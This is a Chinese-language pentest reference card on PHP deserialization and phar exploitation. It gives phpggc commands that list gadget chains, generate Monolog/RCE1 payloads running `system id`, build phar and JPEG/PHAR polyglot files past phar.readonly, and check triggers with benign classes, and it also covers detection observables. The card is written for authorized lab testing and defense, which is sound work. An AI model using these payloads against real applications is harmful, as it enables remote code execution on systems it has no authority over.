# PHP 反序列化与 phar 利用检查（R-WEB-41）

- 服务：PHP 反序列化入口、POP 链与 phar 元数据 ｜ 端口：HTTP/HTTPS 目标端口 ｜ 动作：查询 phpggc 链和版本条件、生成 serialized/base64/urlencoded/phar 载荷、核对 `phar.readonly` 与 phar 扩展，并用良性类验证 `unserialize` 与 `phar://` 触发条件 ｜ 工具：phpggc、PHP 8.4.27、file ｜ 适用系统与版本：Kali GNU/Linux Rolling（WSL2），PHP CLI 8.4.27，phpggc（`/usr/share/phpggc/phpggc`） ｜ 前提：已获授权的测试应用或本地隔离靶场；只在测试脚本中使用良性类或测试实例验证，不对生产系统直接投递命令执行载荷 ｜ 占位符：`<CHAIN>`、`<FUNC>`、`<PARAM>`、`<PHPGGC_ENTRY>`、`<JPEG_PATH>`、`<BUILD_PHAR_SCRIPT>`、`<TRIGGER_SCRIPT>` ｜ 证据状态：靶场实测

## phpggc 链与输出格式

`phpggc -l | head -20`
条件：需要查看本机 phpggc 提供的链名称、适用版本、类型和触发向量，先判断是否存在与目标框架匹配的链时使用。
作用：输出 Gadget Chains 表；本地可见 `Bitrix/RCE1`、`CakePHP/RCE1`、`CodeIgniter4/RCE1` 等链及版本范围、`__destruct` 向量；表内容随 phpggc 版本变化，不能把链名直接当作目标可利用结论。
`phpggc -l Laravel | head && phpggc -l ThinkPHP | head`
条件：已通过源码、响应或依赖线索判断目标可能使用 Laravel/ThinkPHP 等框架，需要筛选对应链时使用。
作用：本地输出 Laravel/RCE1、RCE2、RCE3 与 ThinkPHP/FW1、FW2、RCE1 等候选及版本区间；必须结合目标实际版本、依赖类是否存在和 magic 方法可触发条件判断。
`phpggc -i Monolog/RCE1`
条件：需要读取单条链的版本范围、类型、触发向量和参数语法，准备生成测试载荷时使用。
作用：本地输出 `Name: Monolog/RCE1`、`Version: 1.4.1 <= 1.6.0 1.17.2 <= 2.7.0+`、`Type: RCE (Function call)`、`Vector: __destruct`，并提示参数形式 `phpggc Monolog/RCE1 <function> <parameter>`。
`phpggc Monolog/RCE1 system id 2>/dev/null | head -c 180`
条件：需要在授权靶场生成测试用 serialized 载荷，或核对链输出格式时使用；PHP 8.4 下 phpggc 可能向 stderr 输出 dynamic property 弃用警告，重定向 stderr 以免污染串联载荷。
作用：本地 stdout 以 `O:32:"Monolog\Handler\SyslogUdpHandler"...` 开始；链内类名、属性和长度随 phpggc 版本变化，载荷应保存为二进制文件而不是直接粘到终端日志。
`phpggc -b Monolog/RCE1 system id 2>/dev/null | head -c 120`
条件：需要把 serialized 载荷转为 Base64，便于放入仅接受文本的参数或请求体时使用。
作用：本地输出以 `TzozMjoiTW9ub2xv...` 开头的 Base64 字符串；目标需要 Base64 解码后再 unserialize，不能把编码后的字符串直接当序列化数据。
`phpggc -u Monolog/RCE1 system id 2>/dev/null | head -c 160`
条件：需要把 payload 做 URL 编码，检查 Cookie/表单/查询参数中可传输的表示时使用。
作用：本地输出以 `O%3A32%3A%22Monolog%5CHandler...` 开头；URL 编码只改变传输表示，不改变应用是否调用 `unserialize` 或 magic 方法。

## phar 前提与构造

`php -r 'echo "phar.readonly=".ini_get("phar.readonly")." phar.ext=".(extension_loaded("phar")?"yes":"no")."\n";'`
条件：需要确认 PHP 的 phar 扩展是否可用，以及创建 PHAR 是否被 `phar.readonly` 限制时使用。
作用：本地输出 `phar.readonly=1 phar.ext=yes`；`readonly=1` 时仍可读取/触发已有 phar，但创建 phar 会被拒绝，需要用 `php -d phar.readonly=0` 的隔离 CLI 创建。
`php -d phar.readonly=0 <PHPGGC_ENTRY> -p phar -o payload.phar <CHAIN> <FUNC> <PARAM> 2>/dev/null`
条件：需要在隔离靶场生成带 phpggc 元数据的 PHAR 文件时使用；Kali/Debian 包入口为 `/usr/share/phpggc/phpggc`，其他安装方式应替换为实际 PHP 入口。
作用：本地直接用 `phpggc -p phar` 时返回 `ERROR: Cannot create phar: phar.readonly is set to 1`；改为 `php -d phar.readonly=0 /usr/share/phpggc/phpggc ...` 后生成 459 字节的 `PHP phar archive with SHA1 signature` 文件。
`file payload.phar`
条件：需要确认 phpggc 输出确实是 PHAR 容器，或排查被截断/只输出错误信息时使用。
作用：本地根据签名格式输出 `PHP phar archive with SHA1 signature`（也可能为 SHA256）；若只显示文本或空文件，应检查 `phar.readonly`、phpggc 参数顺序和 stderr 报错。
`php -d phar.readonly=0 <PHPGGC_ENTRY> -pj <JPEG_PATH> -o payload.jpg <CHAIN> <FUNC> <PARAM> 2>/dev/null`
条件：需要准备 JPEG/PHAR polyglot，测试以图片上传为入口且后端随后以 phar 路径访问文件的场景时使用；只在授权靶场执行。
作用：本地用一张小 JPEG 生成 9974 字节的 `JPEG image data` 文件；`file` 可能只报 JPEG，实际是否触发需用目标 PHP 的文件操作和 phar 包装器验证。

## 本地触发条件验证

`php -d phar.readonly=0 <BUILD_PHAR_SCRIPT> && php <TRIGGER_SCRIPT>`
条件：需要在本地用良性测试类验证 PHAR 元数据是否会被反序列化时使用；两个脚本必须声明同名测试类，且触发脚本只执行 `file_exists`/`filesize` 等文件操作，不访问真实数据。
作用：本地良性类带 `__wakeup()` 和 `__destruct()` 时，`file_exists('phar://payload.phar/test.txt')` 返回 true 并依次写 wakeup/destruct 标记；这说明 `phar://` 文件函数可触发 metadata 反序列化，PHP 8.4 上同样成立。
`php -r 'class Lab { public $name="x"; function __wakeup(){ echo "wakeup\n"; } function __destruct(){ echo "destruct\n"; } } $s=serialize(new Lab()); echo $s,"\n"; unserialize($s);'`
条件：需要对照普通 `unserialize()` 与 phar 元数据触发差异，确认测试类 magic 方法会被调用时使用；只用于本地环境。
作用：本地类在 `unserialize()` 时触发 `__wakeup`，脚本结束触发 `__destruct`；如果应用只传入字符串而未调用 `unserialize`/phar 文件函数，则 magic 方法不会执行。
`php -r 'echo phpversion()," ",ini_get("phar.readonly"),"\n";'`
条件：需要在记录证据时保存 PHP 版本与 phar 配置，避免把不同 PHP 版本的行为混为一谈时使用。
作用：输出版本与 `phar.readonly` 值；不同版本对 magic 方法、类型声明和 phar 元数据可能有差异，复现时应与目标版本对照。

## 预期输出与失败分支

- 本地已验证 phpggc 链列表与单链信息、serialized/base64/URL 编码输出、PHP 8.4 下 `phar.readonly=1` 阻止创建以及用 `php -d phar.readonly=0` 绕过创建限制、PHAR 文件类型识别，和良性类在 `unserialize()`/`phar://` 文件操作下的 magic 方法触发。
- 常见失败包括目标框架不在 phpggc 链版本范围内、依赖类未加载、目标未调用 `unserialize`/phar 文件函数、`phar.readonly` 影响创建（不影响读取）、上传后被二次编码或重命名、PHP 8.x 对 magic 方法签名/动态属性的弃用警告，以及 WAF 拦截二进制的 `O:` 或 `phar://`；应逐项核对原始响应。
- POP 链不是通用 RCE：需要目标类、魔术方法调用路径和参数可控三者同时成立；phpggc 输出中的版本范围是匹配线索，不是目标存在漏洞的证明。
- phar 触发依赖目标代码对攻击者可控路径执行 `file_exists`、`filesize`、`file_get_contents`、`getimagesize` 等文件函数；仅在授权和隔离环境验证，禁止对生产系统投递命令执行载荷。

## 对应检测观测

- Web/应用日志中异常的序列化数据（`O:` 开头、含空字节或类名）、Base64/URL 编码后的长参数、上传 `.phar`/JPEG+PHAR polyglot、`phar://` 字符串或异常文件路径访问，可作为检测线索。
- PHP-FPM/应用错误日志中的 `unserialize()` 警告、类未找到、`phar` 元数据解析错误、动态属性弃用告警和文件函数失败；WAF 对二进制请求体、`phar` 关键字的拦截也值得关联。
- EDR/主机侧对 Web 进程异常执行子进程、临时文件写入和出站连接的观测；若使用本地 RFI/LDAP 回调进行验证，应同时记录回连日志和授权范围。

## 来源与许可

- 项目自行补写，MIT 许可；在 Kali GNU/Linux Rolling（WSL2）本地隔离 PHP 8.4.27 靶场使用 phpggc 与良性测试类实测链信息、载荷格式、phar 创建限制和 `phar://` 触发条件。
- phpggc 按上游许可发布，PHP 按 PHP License 发布；链版本和参数语法以本机 phpggc 版本为准。卡片不包含真实目标、真实命令执行结果或生产载荷。
